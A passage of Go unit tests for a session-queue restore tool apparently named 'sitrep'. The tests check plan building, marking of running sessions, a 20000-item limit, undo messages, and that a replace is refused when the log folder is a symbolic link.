		t.Errorf("ambiguous: %v", err)
	}
	if _, err := MakePlanWith(dst, a, Options{Only: "zzzz"}); err == nil || !strings.Contains(err.Error(), "--summary") {
		t.Errorf("none: %v", err)
	}
	p, _ := MakePlanWith(dst, a, Options{Only: "deck", Replace: true})
	if p.Log != nil {
		t.Error("one queue is not the log")
	}
	if p, _ := MakePlanWith(dst, a, Options{}); p.Vanished != 3 {
		t.Errorf("three sessions are not here: %d", p.Vanished)
	}
}

func TestThePlanSaysWhichQueuesBelongToRunningSessions(t *testing.T) {
	a, dst := replaceFixture(t)
	p, err := MakePlanWith(dst, a, Options{Replace: true})
	if err != nil {
		t.Fatal(err)
	}
	p.MarkRunning(func(id state.ID) bool { return id == "abc123" }, true)
	n := 0
	for _, qp := range p.Queues {
		if qp.Running {
			n++
			if qp.Dest != "abc123" {
				t.Errorf("%s is marked", qp.Dest)
			}
		}
	}
	if n != 1 || p.RunningQueues() != 1 || !p.RegistryOK {
		t.Errorf("%d marked, %d running queues", n, p.RunningQueues())
	}
	p.MarkRunning(func(state.ID) bool { return true }, false)
	if p.RunningQueues() != 0 || p.RegistryOK {
		t.Error("when the registry could not be read nothing is marked, and the plan says it could not tell")
	}
}

func TestTheTwentyThousandItemLimitIsNamedAsSuch(t *testing.T) {
	src := newStore(t)
	for i := 0; i < 5; i++ {
		id := state.ID(fmt.Sprintf("sess%04d", i))
		put(t, src, id, "notes", "Objective: x\n")
		put(t, src, id, "queue", strings.Repeat("item\n", MaxQueueItems))
	}
	a := archiveOf(t, src)
	if _, err := MakePlanWith(newStore(t), a, Options{}); err == nil || !strings.Contains(err.Error(), "more than 20000 items") {
		t.Errorf("%v", err)
	}
}

func TestAReplaceTellsHowToUndoItAndRefusesBeforeTheQueuesWhenTheLogFolderIsALink(t *testing.T) {
	a, dst := replaceFixture(t)
	p, _ := MakePlanWith(dst, a, Options{Replace: true})
	out := ApplyWith(dst, p, ApplyOptions{Now: at})
	if len(out) == 0 || !strings.Contains(out[0].What, "to undo this: sitrep restore --replace ") || !strings.Contains(out[0].What, "pre-restore-") {
		t.Errorf("%+v", out)
	}
	// with a log to put back and a link where its folder belongs, nothing is changed
	src := newStore(t)
	put(t, src, "abc123", "notes", "Objective: x\n")
	put(t, src, "abc123", "queue", "from archive\n")
	os.MkdirAll(filepath.Join(src.Dir, "log"), 0o700)
	os.WriteFile(filepath.Join(src.Dir, "log", "current.jsonl"), []byte(`{"e":"aaaa","t":"2026-11-30T18:00:00Z","host":"mbp","id":"abc123","op":"queue.add","text":"one"}`+"\n"), 0o600)
	a2 := archiveOf(t, src)
	dst2 := newStore(t)
	put(t, dst2, "abc123", "notes", "Objective: x\n")
	put(t, dst2, "abc123", "queue", "mine\n")
	elsewhere := t.TempDir()
	if err := os.Symlink(elsewhere, filepath.Join(dst2.Dir, "log")); err != nil {
		t.Fatal(err)
	}
	p2, err := MakePlanWith(dst2, a2, Options{Replace: true})
	if err != nil {
		t.Fatal(err)
	}
	out2 := ApplyWith(dst2, p2, ApplyOptions{Now: at})
	if len(out2) != 1 || out2[0].Err == nil || !strings.Contains(out2[0].What, "nothing was changed") {
		t.Errorf("%+v", out2)
	}
	if got := texts(queue.Queue{Store: dst2}, "abc123"); got != "mine" {
		t.Errorf("the queue changed: %q", got)
	}
	if _, err := os.Stat(filepath.Join(dst2.Dir, "backups")); !os.IsNotExist(err) {
		t.Errorf("the state was saved for a replace that did not happen: %v", err)
	}
}
